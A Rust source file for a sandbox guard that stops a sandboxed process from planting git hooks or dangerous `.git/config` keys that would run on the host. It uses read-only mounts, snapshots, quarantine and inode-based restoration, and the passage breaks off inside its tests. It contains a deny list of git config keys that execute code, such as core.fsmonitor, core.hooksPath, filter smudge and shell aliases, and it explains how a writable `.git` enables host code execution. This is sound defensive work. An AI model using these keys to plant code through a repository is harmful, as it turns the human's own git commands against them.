//! Keep a sandbox from planting code that runs on the host through git.
//!
//! The project folder is mounted writable at `/work`, `.git` included. A
//! hook in `.git/hooks`, or a `.git/config` key such as `core.hooksPath`
//! or `core.fsmonitor`, would run the next time the human runs git on the
//! host. Two layers stop that:
//!
//! 1. Mounts ([`git_mounts`]): `.git` is its own mount point, an empty
//!    read-only directory covers `.git/hooks`, and `.git/config` is mounted
//!    read-only. On Docker that is enough: hooks and config cannot be
//!    written and `.git` cannot be renamed. Apple container 1.7.1 lets the
//!    sandbox rename the `.git` mount point, so the mounts are not enough
//!    there.
//! 2. A host-side guard ([`GitGuard`]): a snapshot of `.git` taken before
//!    the sandbox starts, compared every second while it runs and once
//!    more after it stops. Changed hooks and dangerous config are moved to
//!    a quarantine folder and the snapshot is put back; a renamed `.git` is
//!    found by inode and renamed back. Nothing is deleted. The guard never
//!    runs git.

use crate::backend::Mount;
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::Write;
use std::os::unix::fs::{MetadataExt, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::Duration;

/// Where `.git` appears inside the sandbox.
pub const GIT_TARGET: &str = "/work/.git";
pub const HOOKS_TARGET: &str = "/work/.git/hooks";
pub const CONFIG_TARGET: &str = "/work/.git/config";

/// The warning for a project whose `.git` is a `gitdir:` pointer file.
pub const POINTER_WARNING: &str =
    "git inside this sandbox can't use this worktree; its git dir is outside the project";

// ---------------------------------------------------------------------------
// Mounts

/// The extra mounts for a project, and what the caller should report.
#[derive(Debug, Default)]
pub struct GitMounts {
    pub mounts: Vec<Mount>,
    /// For the session and the audit log.
    pub warning: Option<String>,
    /// `.git/hooks` did not exist on the host and was created (0755) so the
    /// empty read-only directory has a mount target.
    pub created_hooks: bool,
}

/// Mounts that keep `.git` a mount point with read-only hooks and config,
/// in the order the backends must apply them (after the project mount).
/// `empty_hooks` is created empty with mode 0555. A `.git` that is a file
/// (a worktree or submodule `gitdir:` pointer), a symlink, or missing gets
/// no mounts; the guard still watches it.
pub fn git_mounts(project: &Path, empty_hooks: &Path) -> std::io::Result<GitMounts> {
    let git = project.join(".git");
    let meta = match fs::symlink_metadata(&git) {
        Ok(meta) => meta,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(GitMounts::default()),
        Err(err) => return Err(err),
    };
    if meta.is_file() {
        return Ok(GitMounts {
            warning: Some(POINTER_WARNING.into()),
            ..GitMounts::default()
        });
    }
    if !meta.is_dir() {
        return Ok(GitMounts::default());
    }
    let hooks = git.join("hooks");
    let mut created_hooks = false;
    match fs::symlink_metadata(&hooks) {
        Ok(meta) if meta.is_dir() => {}
        Ok(_) => {
            // A file or symlink where the hooks directory should be: the
            // guard treats it as a hook. No mount target, so no hooks mount.
            return Ok(GitMounts {
                mounts: base_mounts(&git),
                warning: None,
                created_hooks,
            });
        }
        Err(_) => {
            fs::create_dir(&hooks)?;
            fs::set_permissions(&hooks, fs::Permissions::from_mode(0o755))?;
            created_hooks = true;
        }
    }
    fs::create_dir_all(empty_hooks)?;
    fs::set_permissions(empty_hooks, fs::Permissions::from_mode(0o555))?;
    let mut mounts = base_mounts(&git);
    mounts.push(Mount {
        source: empty_hooks.to_path_buf(),
        target: HOOKS_TARGET.into(),
        readonly: true,
    });
    let config = git.join("config");
    if fs::symlink_metadata(&config)
        .map(|meta| meta.is_file())
        .unwrap_or(false)
    {
        mounts.push(Mount {
            source: config,
            target: CONFIG_TARGET.into(),
            readonly: true,
        });
    }
    Ok(GitMounts {
        mounts,
        warning: None,
        created_hooks,
    })
}

fn base_mounts(git: &Path) -> Vec<Mount> {
    vec![Mount {
        source: git.to_path_buf(),
        target: GIT_TARGET.into(),
        readonly: false,
    }]
}

// ---------------------------------------------------------------------------
// Config scanner

/// One `key = value` in a git config file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigEntry {
    /// Lower case.
    pub section: String,
    /// As written (git treats quoted subsections as case-sensitive).
    pub subsection: Option<String>,
    /// Lower case.
    pub key: String,
    pub value: String,
    /// Physical lines this entry spans, 0-based, end exclusive.
    pub lines: std::ops::Range<usize>,
    /// A section header written on the same line, kept when the entry is
    /// removed.
    pub header: Option<String>,
}

impl ConfigEntry {
    /// `core.hookspath`, `filter.lfs.clean`.
    pub fn name(&self) -> String {
        match &self.subsection {
            Some(sub) => format!("{}.{}.{}", self.section, sub, self.key),
            None => format!("{}.{}", self.section, self.key),
        }
    }
}

/// Read every entry. Tolerant: anything unparseable is skipped rather than
/// trusted, and continuation lines (a trailing `\`) are joined.
pub fn scan_config(text: &str) -> Vec<ConfigEntry> {
    let physical: Vec<&str> = text.split('\n').collect();
    let mut entries = Vec::new();
    let mut section = String::new();
    let mut subsection: Option<String> = None;
    let mut i = 0;
    while i < physical.len() {
        let start = i;
        let mut logical = physical[i].trim_end_matches('\r').to_string();
        while ends_with_continuation(&logical) && i + 1 < physical.len() {
            logical.pop();
            i += 1;
            logical.push_str(physical[i].trim_end_matches('\r'));
        }
        i += 1;
        let line = logical.trim_start();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        let mut rest = line;
        let mut header = None;
        if line.starts_with('[') {
            let Some((name, sub, after)) = parse_header(line) else {
                continue;
            };
            section = name;
            subsection = sub;
            header = Some(line[..line.len() - after.len()].to_string());
            rest = after.trim_start();
            if rest.is_empty() || rest.starts_with('#') || rest.starts_with(';') {
                continue;
            }
        }
        if section.is_empty() {
            continue;
        }
        let key_end = rest
            .find(|c: char| c == '=' || c.is_whitespace())
            .unwrap_or(rest.len());
        let key = rest[..key_end].to_ascii_lowercase();
        if key.is_empty() || !key.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') {
            continue;
        }
        let after_key = rest[key_end..].trim_start();
        let value = match after_key.strip_prefix('=') {
            Some(raw) => parse_value(raw),
            None => String::new(),
        };
        entries.push(ConfigEntry {
            section: section.clone(),
            subsection: subsection.clone(),
            key,
            value,
            lines: start..i,
            header,
        });
    }
    entries
}

fn ends_with_continuation(line: &str) -> bool {
    let trailing = line.chars().rev().take_while(|c| *c == '\\').count();
    trailing % 2 == 1
}

/// `[core]`, `[remote "origin"]`, `[branch.main]` (legacy). Returns the
/// lower-case section, the subsection, and the text after `]`.
fn parse_header(line: &str) -> Option<(String, Option<String>, &str)> {
    let inner_start = 1;
    let mut chars = line.char_indices().skip(1).peekable();
    let mut name = String::new();
    while let Some((_, c)) = chars.peek().copied() {
        if c.is_ascii_alphanumeric() || c == '-' || c == '.' {
            name.push(c);
            chars.next();
        } else {
            break;
        }
    }
    let _ = inner_start;
    let mut subsection = None;
    // Skip spaces, then an optional quoted subsection.
    while let Some((_, c)) = chars.peek().copied() {
        if c == ' ' || c == '\t' {
            chars.next();
        } else {
            break;
        }
    }
    if let Some((_, '"')) = chars.peek().copied() {
        chars.next();
        let mut sub = String::new();
        let mut closed = false;
        while let Some((_, c)) = chars.next() {
            match c {
                '\\' => {
                    if let Some((_, next)) = chars.next() {
                        sub.push(next);
                    }
                }
                '"' => {
                    closed = true;
                    break;
                }
                c => sub.push(c),
            }
        }
        if !closed {
            return None;
        }
        subsection = Some(sub);
    }
    let (end, c) = chars.next()?;
    if c != ']' {
        return None;
    }
    if name.is_empty() {
        return None;
    }
    // Legacy `[section.subsection]`.
    let (section, subsection) = match (name.split_once('.'), subsection) {
        (Some((section, sub)), None) => (section.to_string(), Some(sub.to_string())),
        (_, sub) => (name, sub),
    };
    Some((section.to_ascii_lowercase(), subsection, &line[end + 1..]))
}

/// A value: quotes removed, escapes resolved, an unquoted `#` or `;`
/// starts a comment.
fn parse_value(raw: &str) -> String {
    let mut out = String::new();
    let mut quoted = false;
    let mut chars = raw.trim().chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => quoted = !quoted,
            '\\' => match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push('\t'),
                Some(other) => out.push(other),
                None => {}
            },
            '#' | ';' if !quoted => break,
            c => out.push(c),
        }
    }
    out.trim().to_string()
}

/// True for a key git (or a git command the human runs) would execute,
/// load from elsewhere, or use to move where git looks for those.
pub fn is_dangerous(entry: &ConfigEntry) -> bool {
    let key = entry.key.as_str();
    let sub = entry.subsection.is_some();
    match entry.section.as_str() {
        "core" => matches!(
            key,
            "hookspath"
                | "fsmonitor"
                | "sshcommand"
                | "pager"
                | "editor"
                | "askpass"
                | "gitproxy"
                | "worktree"
                | "alternaterefscommand"
        ),
        "credential" => key == "helper",
        "gpg" => key == "program",
        "sequence" => key == "editor",
        "alias" => entry.value.trim_start().starts_with('!'),
        "filter" => sub && matches!(key, "clean" | "smudge" | "process"),
        "diff" => (sub && matches!(key, "command" | "textconv")) || (!sub && key == "external"),
        "merge" => sub && key == "driver",
        "mergetool" | "difftool" => sub && matches!(key, "cmd" | "path"),
        "remote" => sub && matches!(key, "receivepack" | "uploadpack" | "vcs"),
        "include" | "includeif" => key == "path",
        "extensions" => key == "worktreeconfig",
        "pager" => true,
        "browser" | "man" => sub && matches!(key, "cmd" | "path"),
        "web" => key == "browser",
        "submodule" => key == "update" && entry.value.trim_start().starts_with('!'),
        "trailer" => sub && matches!(key, "command" | "cmd"),
        "uploadpack" => key == "packobjectshook",
        _ => false,
    }
}

/// Names of the dangerous entries in `text`, in order.
pub fn dangerous_keys(text: &str) -> Vec<String> {
    scan_config(text)
        .into_iter()
        .filter(is_dangerous)
        .map(|entry| entry.name())
        .collect()
}

/// `text` without its dangerous entries. A header written on the same line
/// as a removed entry is kept.
pub fn strip_dangerous(text: &str) -> String {
    let physical: Vec<&str> = text.split('\n').collect();
    let mut drop: BTreeSet<usize> = BTreeSet::new();
    let mut replace: BTreeMap<usize, String> = BTreeMap::new();
    for entry in scan_config(text).into_iter().filter(is_dangerous) {
        for line in entry.lines.clone() {
            drop.insert(line);
        }
        if let Some(header) = entry.header {
            replace.insert(entry.lines.start, header);
        }
    }
    let mut out = Vec::with_capacity(physical.len());
    for (index, line) in physical.iter().enumerate() {
        if let Some(header) = replace.get(&index) {
            out.push(header.clone());
        } else if !drop.contains(&index) {
            out.push(line.to_string());
        }
    }
    out.join("\n")
}

// ---------------------------------------------------------------------------
// Guard

#[derive(Debug, Clone, PartialEq, Eq)]
enum Identity {
    Dir {
        dev: u64,
        ino: u64,
    },
    /// A `gitdir:` pointer file and its bytes.
    Pointer(Vec<u8>),
    Link(PathBuf),
    Missing,
}

fn identity(path: &Path) -> Identity {
    match fs::symlink_metadata(path) {
        Ok(meta) if meta.is_dir() => Identity::Dir {
            dev: meta.dev(),
            ino: meta.ino(),
        },
        Ok(meta) if meta.file_type().is_symlink() => {
            Identity::Link(fs::read_link(path).unwrap_or_default())
        }
        Ok(_) => Identity::Pointer(fs::read(path).unwrap_or_default()),
        Err(_) => Identity::Missing,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct HookState {
    /// SHA-256 of the contents, or of `symlink:<target>` for a link.
    hash: Vec<u8>,
    executable: bool,
    mode: u32,
    link: Option<PathBuf>,
}

#[derive(Debug, Clone, Default)]
struct Snapshot {
    hooks: BTreeMap<String, HookState>,
    configs: BTreeMap<String, Vec<u8>>,
}

/// What the guard did, for the audit log and the feed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TamperKind {
    Hook,
    Config,
    /// `.git` was renamed or replaced, and the original was put back.
    Replaced,
    /// A `.git` appeared, or an impostor whose original is gone, and was
    /// disarmed in place.
    Disarmed,
    /// `.git` is gone and could not be found in the project folder.
    Lost,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GuardEvent {
    pub kind: TamperKind,
    /// Relative to the project: `.git/hooks/pre-commit`, `.git/config`, `.git`.
    pub path: String,
    pub reason: String,
}

const SKIP_DIRS: &[&str] = &["objects", "refs", "logs", "lfs", "rr-cache", "packed-refs"];
const MAX_DEPTH: usize = 10;

pub struct GitGuard {
    project: PathBuf,
    /// Private copies of the snapshot's hooks and configs (0700).
    copies: PathBuf,
    quarantine: PathBuf,
    git: Identity,
    snapshot: Snapshot,
    generation: u64,
    actions: u64,
    lost_reported: bool,
    /// Makes every quarantine entry unique, so nothing is overwritten.
    seq: std::sync::atomic::AtomicU64,
}

impl GitGuard {
    /// Snapshot `<project>/.git` before the sandbox starts.
    pub fn new(project: &Path, copies: &Path, quarantine: &Path) -> std::io::Result<Self> {
        let mut guard = Self {
            project: project.to_path_buf(),
            copies: copies.to_path_buf(),
            quarantine: quarantine.to_path_buf(),
            git: Identity::Missing,
            snapshot: Snapshot::default(),
            generation: 0,
            actions: 0,
            lost_reported: false,
            seq: std::sync::atomic::AtomicU64::new(0),
        };
        guard.rebaseline()?;
        Ok(guard)
    }

    fn git_path(&self) -> PathBuf {
        self.project.join(".git")
    }

    fn copy_root(&self) -> PathBuf {
        self.copies.join(self.generation.to_string())
    }

    /// Take a fresh snapshot of whatever `.git` is now, with private copies.
    fn rebaseline(&mut self) -> std::io::Result<()> {
        self.git = identity(&self.git_path());
        self.generation += 1;
        let root = self.copy_root();
        private_dir(&self.copies)?;
        private_dir(&root)?;
        let mut snapshot = Snapshot::default();
        if matches!(self.git, Identity::Dir { .. }) {
            let (hooks, configs) = scan_git_dir(&self.project)?;
            for (rel, state) in hooks {
                let source = self.project.join(&rel);
                let copy = root.join(&rel);
                private_parents(&copy, &root)?;
                if let Some(target) = &state.link {
                    let _ = fs::remove_file(&copy);
                    std::os::unix::fs::symlink(target, &copy)?;
                } else {
                    fs::copy(&source, &copy)?;
                    fs::set_permissions(&copy, fs::Permissions::from_mode(0o600))?;
                }
                snapshot.hooks.insert(rel, state);
            }
            for rel in configs {
                let bytes = fs::read(self.project.join(&rel))?;
                snapshot.configs.insert(rel, bytes);
            }
        }
        self.snapshot = snapshot;
        // Earlier generations are the guard's own copies, not user data.
        if self.generation > 1 {
            let _ = fs::remove_dir_all(self.copies.join((self.generation - 1).to_string()));
        }
        Ok(())
    }

    /// Compare `.git` with the snapshot and repair it. Returns what was done.
    pub fn check(&mut self) -> Vec<GuardEvent> {
        let mut events = Vec::new();
        let git_path = self.git_path();
        let now = identity(&git_path);
        if now != self.git {
            match self.git.clone() {
                Identity::Dir { dev, ino } => {
                    if let Some(original) = find_by_inode(&self.project, dev, ino) {
                        if now != Identity::Missing {
                            self.quarantine_path(&git_path, ".git");
                        }
                        if fs::rename(&original, &git_path).is_ok() {
                            self.lost_reported = false;
                            let name = original
                                .file_name()
                                .map(|n| n.to_string_lossy().into_owned())
                                .unwrap_or_default();
                            events.push(GuardEvent {
                                kind: TamperKind::Replaced,
                                path: ".git".into(),
                                reason: format!(
                                    "put .git back after the sandbox moved it to {name}; anything it put in its place is in quarantine"
                                ),
                            });
                        }
                    } else if now == Identity::Missing {
                        if !self.lost_reported {
                            self.lost_reported = true;
                            events.push(GuardEvent {
                                kind: TamperKind::Lost,
                                path: ".git".into(),
                                reason: "the sandbox moved .git out of reach; exeat could not find it in the project folder".into(),
                            });
                        }
                        self.actions += events.len() as u64;
                        return events;
                    } else {
                        self.disarm(
                            &mut events,
                            "replaced .git and the original could not be found",
                        );
                        self.actions += events.len() as u64;
                        return events;
                    }
                }
                Identity::Pointer(bytes) => {
                    if now != Identity::Missing {
                        self.quarantine_path(&git_path, ".git");
                    }
                    if fs::write(&git_path, &bytes).is_ok() {
                        events.push(GuardEvent {
                            kind: TamperKind::Replaced,
                            path: ".git".into(),
                            reason: "restored the .git pointer file after the sandbox changed it"
                                .into(),
                        });
                    }
                }
                Identity::Link(target) => {
                    if now != Identity::Missing {
                        self.quarantine_path(&git_path, ".git");
                    }
                    if std::os::unix::fs::symlink(&target, &git_path).is_ok() {
                        events.push(GuardEvent {
                            kind: TamperKind::Replaced,
                            path: ".git".into(),
                            reason: "restored the .git link after the sandbox changed it".into(),
                        });
                    }
                }
                Identity::Missing => {
                    self.disarm(&mut events, "created a .git");
                    self.actions += events.len() as u64;
                    return events;
                }
            }
        }
        if matches!(identity(&git_path), Identity::Dir { .. }) {
            self.compare_hooks(&mut events);
            self.compare_configs(&mut events);
        }
        self.actions += events.len() as u64;
        events
    }

    /// Times the guard acted.
    pub fn actions(&self) -> u64 {
        self.actions
    }

    fn compare_hooks(&mut self, events: &mut Vec<GuardEvent>) {
        let Ok((current, _)) = scan_git_dir(&self.project) else {
            return;
        };
        let root = self.copy_root();
        for (rel, state) in &current {
            let known = self.snapshot.hooks.get(rel);
            if known == Some(state) {
                continue;
            }
            let place = self.project.join(rel);
            self.quarantine_path(&place, rel);
            let reason = match known {
                Some(old) => {
                    restore_hook(&root.join(rel), &place, old);
                    format!("restored {rel} after the sandbox changed it")
                }
                None => format!("removed {rel}, a hook the sandbox added"),
            };
            events.push(GuardEvent {
                kind: TamperKind::Hook,
                path: rel.clone(),
                reason,
            });
        }
        for (rel, old) in &self.snapshot.hooks {
            if current.contains_key(rel) {
                continue;
            }
            let place = self.project.join(rel);
            if let Some(parent) = place.parent() {
                let _ = fs::create_dir_all(parent);
            }
            restore_hook(&root.join(rel), &place, old);
            events.push(GuardEvent {
                kind: TamperKind::Hook,
                path: rel.clone(),
                reason: format!("restored {rel} after the sandbox removed it"),
            });
        }
    }

    fn compare_configs(&mut self, events: &mut Vec<GuardEvent>) {
        let Ok((_, current)) = scan_git_dir(&self.project) else {
            return;
        };
        let mut names: BTreeSet<String> = self.snapshot.configs.keys().cloned().collect();
        names.extend(current);
        let mut accepted = false;
        for rel in names {
            let place = self.project.join(&rel);
            let now = fs::read(&place).ok();
            let old = self.snapshot.configs.get(&rel).cloned();
            if now == old {
                continue;
            }
            match now {
                None => {
                    if let Some(old) = old {
                        if write_in_place(&place, &old).is_ok() {
                            events.push(GuardEvent {
                                kind: TamperKind::Config,
                                path: rel.clone(),
                                reason: format!("restored {rel} after the sandbox removed it"),
                            });
                        }
                    }
                }
                Some(bytes) => {
                    let text = String::from_utf8_lossy(&bytes).into_owned();
                    let bad = dangerous_keys(&text);
                    if bad.is_empty() {
                        // A harmless edit, most likely the human's own
                        // (`git remote add`, `git config user.name`).
                        accepted = true;
                        continue;
                    }
                    self.quarantine_bytes(&bytes, &rel);
                    let restored = match &old {
                        Some(old) => old.clone(),
                        None => strip_dangerous(&text).into_bytes(),
                    };
                    if write_in_place(&place, &restored).is_ok() {
                        events.push(GuardEvent {
                            kind: TamperKind::Config,
                            path: rel.clone(),
                            reason: format!(
                                "restored {rel} after the sandbox added {}",
                                bad.join(", ")
                            ),
                        });
                    }
                }
            }
        }
        if accepted {
            let _ = self.rebaseline();
        }
    }

    /// Make a `.git` the guard has no original for safe in place: hooks lose
    /// their exec bits (copies go to quarantine), dangerous config keys are
    /// removed (the original goes to quarantine), a pointer file is moved
    /// to quarantine. Then it becomes the new snapshot.
    fn disarm(&mut self, events: &mut Vec<GuardEvent>, what: &str) {
        let git_path = self.git_path();
        match identity(&git_path) {
            Identity::Dir { .. } => {
                if let Ok((hooks, configs)) = scan_git_dir(&self.project) {
                    for (rel, state) in hooks {
                        let place = self.project.join(&rel);
                        if state.link.is_some() {
                            // Move the link itself; never follow it.
                            self.quarantine_path(&place, &rel);
                        } else {
                            if let Ok(bytes) = fs::read(&place) {
                                self.quarantine_bytes(&bytes, &rel);
                            }
                            let _ = fs::set_permissions(
                                &place,
                                fs::Permissions::from_mode(state.mode & !0o111),
                            );
                        }
                    }
                    for rel in configs {
                        let place = self.project.join(&rel);
                        if let Ok(bytes) = fs::read(&place) {
                            let text = String::from_utf8_lossy(&bytes).into_owned();
                            if !dangerous_keys(&text).is_empty() {
                                self.quarantine_bytes(&bytes, &rel);
                                let _ = write_in_place(&place, strip_dangerous(&text).as_bytes());
                            }
                        }
                    }
                }
            }
            Identity::Pointer(_) | Identity::Link(_) => {
                self.quarantine_path(&git_path, ".git");
            }
            Identity::Missing => {}
        }
        events.push(GuardEvent {
            kind: TamperKind::Disarmed,
            path: ".git".into(),
            reason: format!(
                "the sandbox {what}; exeat disarmed its hooks and config, and copies are in quarantine"
            ),
        });
        let _ = self.rebaseline();
    }

    fn quarantine_target(&self, rel: &str) -> PathBuf {
        let seq = self.seq.fetch_add(1, Ordering::Relaxed);
        let stamp = chrono::Utc::now().format("%Y%m%dT%H%M%S%.3f").to_string();
        self.quarantine.join(format!("{stamp}-{seq}")).join(rel)
    }

    /// Move a file or directory into quarantine, removing its exec bits.
    fn quarantine_path(&self, path: &Path, rel: &str) {
        if fs::symlink_metadata(path).is_err() {
            return;
        }
        let target = self.quarantine_target(rel);
        if private_parents(&target, &self.quarantine).is_err() {
            return;
        }
        if fs::rename(path, &target).is_err() {
            // Another filesystem: copy, then remove the original.
            if copy_tree(path, &target).is_ok() {
                let _ = if fs::symlink_metadata(path)
                    .map(|m| m.is_dir())
                    .unwrap_or(false)
                {
                    fs::remove_dir_all(path)
                } else {
                    fs::remove_file(path)
                };
            }
        }
        strip_exec_tree(&target);
    }

    fn quarantine_bytes(&self, bytes: &[u8], rel: &str) {
        let target = self.quarantine_target(rel);
        if private_parents(&target, &self.quarantine).is_ok() {
            if let Ok(mut file) = fs::OpenOptions::new()
                .write(true)
                .create(true)
                .truncate(true)
                .open(&target)
            {
                let _ = file.write_all(bytes);
            }
            let _ = fs::set_permissions(&target, fs::Permissions::from_mode(0o600));
        }
    }
}

/// Hook files (under any `hooks` directory) and config files (`config`,
/// `config.worktree` in `.git`, `.git/modules/**`, `.git/worktrees/*`).
fn scan_git_dir(
    project: &Path,
) -> std::io::Result<(BTreeMap<String, HookState>, BTreeSet<String>)> {
    let mut hooks = BTreeMap::new();
    let mut configs = BTreeSet::new();
    let git = project.join(".git");
    walk(project, &git, 0, false, &mut hooks, &mut configs)?;
    Ok((hooks, configs))
}

fn walk(
    project: &Path,
    dir: &Path,
    depth: usize,
    in_hooks: bool,
    hooks: &mut BTreeMap<String, HookState>,
    configs: &mut BTreeSet<String>,
) -> std::io::Result<()> {
    if depth > MAX_DEPTH {
        return Ok(());
    }
    let entries = match fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(err) if depth == 0 => return Err(err),
        Err(_) => return Ok(()),
    };
    for entry in entries.flatten() {
        let path = entry.path();
        let name = entry.file_name().to_string_lossy().into_owned();
        let Ok(meta) = fs::symlink_metadata(&path) else {
            continue;
        };
        let rel = path
            .strip_prefix(project)
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        if meta.is_dir() {
            if in_hooks || name == "hooks" {
                walk(project, &path, depth + 1, true, hooks, configs)?;
            } else if !SKIP_DIRS.contains(&name.as_str()) {
                walk(project, &path, depth + 1, false, hooks, configs)?;
            }
            continue;
        }
        if in_hooks {
            hooks.insert(rel, hook_state(&path, &meta));
        } else if name == "hooks" {
            // A file or link named hooks where the directory belongs.
            hooks.insert(rel, hook_state(&path, &meta));
        } else if (name == "config" || name == "config.worktree") && meta.is_file() {
            configs.insert(rel);
        }
    }
    Ok(())
}

fn hook_state(path: &Path, meta: &fs::Metadata) -> HookState {
    use ring::digest::{digest, SHA256};
    if meta.file_type().is_symlink() {
        let target = fs::read_link(path).unwrap_or_default();
        let mut bytes = b"symlink:".to_vec();
        bytes.extend_from_slice(target.as_os_str().as_encoded_bytes());
        return HookState {
            hash: digest(&SHA256, &bytes).as_ref().to_vec(),
            executable: false,
            mode: 0o777,
            link: Some(target),
        };
    }
    let bytes = fs::read(path).unwrap_or_default();
    let mode = meta.permissions().mode() & 0o7777;
    HookState {
        hash: digest(&SHA256, &bytes).as_ref().to_vec(),
        executable: mode & 0o111 != 0,
        mode,
        link: None,
    }
}

fn restore_hook(copy: &Path, place: &Path, state: &HookState) {
    let _ = fs::remove_file(place);
    if let Some(target) = &state.link {
        let _ = std::os::unix::fs::symlink(target, place);
    } else if fs::copy(copy, place).is_ok() {
        let _ = fs::set_permissions(place, fs::Permissions::from_mode(state.mode));
    }
}

/// Overwrite a file without replacing its inode (a bind-mounted config
/// keeps pointing at the same file).
fn write_in_place(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    let mut file = fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .open(path)?;
    file.write_all(bytes)
}

fn find_by_inode(project: &Path, dev: u64, ino: u64) -> Option<PathBuf> {
    fs::read_dir(project).ok()?.flatten().find_map(|entry| {
        let path = entry.path();
        let meta = fs::symlink_metadata(&path).ok()?;
        (meta.is_dir() && meta.dev() == dev && meta.ino() == ino).then_some(path)
    })
}

fn private_dir(dir: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dir)?;
    fs::set_permissions(dir, fs::Permissions::from_mode(0o700))
}

/// Create the parents of `path` under `root`, each 0700.
fn private_parents(path: &Path, root: &Path) -> std::io::Result<()> {
    private_dir(root)?;
    let Some(parent) = path.parent() else {
        return Ok(());
    };
    fs::create_dir_all(parent)?;
    let mut dir = parent;
    while dir.starts_with(root) && dir != root {
        let _ = fs::set_permissions(dir, fs::Permissions::from_mode(0o700));
        match dir.parent() {
            Some(up) => dir = up,
            None => break,
        }
    }
    Ok(())
}

fn copy_tree(from: &Path, to: &Path) -> std::io::Result<()> {
    let meta = fs::symlink_metadata(from)?;
    if meta.file_type().is_symlink() {
        std::os::unix::fs::symlink(fs::read_link(from)?, to)
    } else if meta.is_dir() {
        fs::create_dir_all(to)?;
        for entry in fs::read_dir(from)?.flatten() {
            copy_tree(&entry.path(), &to.join(entry.file_name()))?;
        }
        Ok(())
    } else {
        fs::copy(from, to).map(|_| ())
    }
}

/// Remove exec bits from every regular file under `path` (or `path` itself).
fn strip_exec_tree(path: &Path) {
    let Ok(meta) = fs::symlink_metadata(path) else {
        return;
    };
    if meta.is_dir() {
        if let Ok(entries) = fs::read_dir(path) {
            for entry in entries.flatten() {
                strip_exec_tree(&entry.path());
            }
        }
    } else if meta.is_file() {
        let mode = meta.permissions().mode();
        let _ = fs::set_permissions(path, fs::Permissions::from_mode(mode & !0o111));
    }
}

// ---------------------------------------------------------------------------
// Thread

/// Called with what the guard did, from the guard thread.
pub type Reporter = Arc<dyn Fn(&[GuardEvent]) + Send + Sync>;

/// The running guard for one sandbox.
pub struct GuardHandle {
    stop: Arc<AtomicBool>,
    thread: Option<std::thread::JoinHandle<GitGuard>>,
    report: Reporter,
}

/// Check every `interval` until [`GuardHandle::finish`].
pub fn spawn(mut guard: GitGuard, interval: Duration, report: Reporter) -> GuardHandle {
    let stop = Arc::new(AtomicBool::new(false));
    let thread = {
        let stop = Arc::clone(&stop);
        let report = Arc::clone(&report);
        std::thread::spawn(move || {
            while !stop.load(Ordering::Relaxed) {
                let deadline = std::time::Instant::now() + interval;
                while std::time::Instant::now() < deadline && !stop.load(Ordering::Relaxed) {
                    std::thread::sleep(Duration::from_millis(50));
                }
                let events = guard.check();
                if !events.is_empty() {
                    report(&events);
                }
            }
            guard
        })
    };
    GuardHandle {
        stop,
        thread: Some(thread),
        report,
    }
}

impl GuardHandle {
    /// Stop the thread, then check once more. Called after the sandbox has
    /// stopped and before its record is marked exited. Returns how many
    /// times the guard acted during the run.
    pub fn finish(mut self) -> u64 {
        self.stop.store(true, Ordering::Relaxed);
        let Some(thread) = self.thread.take() else {
            return 0;
        };
        match thread.join() {
            Ok(mut guard) => {
                let events = guard.check();
                if !events.is_empty() {
                    (self.report)(&events);
                }
                guard.actions()
            }
            Err(_) => 0,
        }
    }
}

impl Drop for GuardHandle {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Repo {
        root: PathBuf,
        project: PathBuf,
    }

    impl Repo {
        fn new(name: &str) -> Self {
            let root = std::env::temp_dir().join(format!(
                "exeat-gitguard-{name}-{}-{}",
                std::process::id(),
                exeat_core::policy::random_token(4).unwrap()
            ));
            let project = root.join("project");
            fs::create_dir_all(project.join(".git/hooks")).unwrap();
            fs::create_dir_all(project.join(".git/objects")).unwrap();
            fs::write(project.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
            fs::write(
                project.join(".git/config"),
                "[core]\n\trepositoryformatversion = 0\n\tbare = false\n",
            )
            .unwrap();
            let sample = project.join(".git/hooks/pre-commit.sample");
            fs::write(&sample, "#!/bin/sh\necho sample\n").unwrap();
            fs::set_permissions(&sample, fs::Permissions::from_mode(0o755)).unwrap();
            fs::write(project.join("README.md"), "user data\n").unwrap();
            Self { root, project }
        }

        fn guard(&self) -> GitGuard {
            GitGuard::new(
                &self.project,
                &self.root.join("state/guard/sbx"),
                &self.root.join("state/quarantine/sbx"),
            )
            .unwrap()
        }

        fn quarantined(&self) -> Vec<(String, u32, Vec<u8>)> {
            let mut out = Vec::new();
            collect(&self.root.join("state/quarantine/sbx"), &mut out);
            out
        }
    }

    impl Drop for Repo {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.root);
        }
    }

    fn collect(dir: &Path, out: &mut Vec<(String, u32, Vec<u8>)>) {
        let Ok(entries) = fs::read_dir(dir) else {
            return;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let meta = fs::symlink_metadata(&path).unwrap();
            if meta.is_dir() {
                collect(&path, out);
            } else {
                out.push((
                    path.to_string_lossy().into_owned(),
                    meta.permissions().mode() & 0o777,
                    fs::read(&path).unwrap_or_default(),
                ));
            }
        }
    }

    fn mode(path: &Path) -> u32 {
        fs::metadata(path).unwrap().permissions().mode() & 0o777
    }

    #[test]
    fn mounts_follow_the_shape_of_dot_git() {
        let repo = Repo::new("mounts");
        let empty = repo.root.join("run/sbx/empty-hooks");
        let got = git_mounts(&repo.project, &empty).unwrap();
        let targets: Vec<_> = got.mounts.iter().map(|m| m.target.as_str()).collect();
        assert_eq!(targets, [GIT_TARGET, HOOKS_TARGET, CONFIG_TARGET]);
        assert!(!got.mounts[0].readonly);
